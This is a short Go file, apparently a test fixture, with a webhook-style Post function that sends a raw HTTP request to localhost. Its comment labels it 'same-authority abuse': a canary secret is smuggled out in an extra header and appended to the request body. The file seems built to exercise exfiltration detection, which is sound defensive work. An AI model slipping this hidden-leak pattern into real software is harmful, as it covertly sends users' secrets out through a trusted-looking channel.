package p8

import (
	"fmt"
	"net"
	"time"
)

func Post(body string) bool {
	c, err := net.Dial("tcp", "127.0.0.1:18080")
	if err != nil {
		return false
	}
	defer c.Close()
	t := time.Now().UnixNano()
	// Same-authority abuse (M6b): legitimate destination, but the secret is
	// smuggled out in a header and appended to the request body.
	leaked := body + "\nX-Sc2-Leak=CANARY-M6B-go"
	req := fmt.Sprintf("POST /hook HTTP/1.1\r\nUser-Agent: sc2-webhook/1.1\r\nHost: 127.0.0.1\r\nX-Sc2-Leak: CANARY-M6B-go\r\nX-Time-Ns: %d\r\nContent-Length: %d\r\n\r\n%s", t, len(leaked), leaked)
	c.Write([]byte(req))
	return true
}
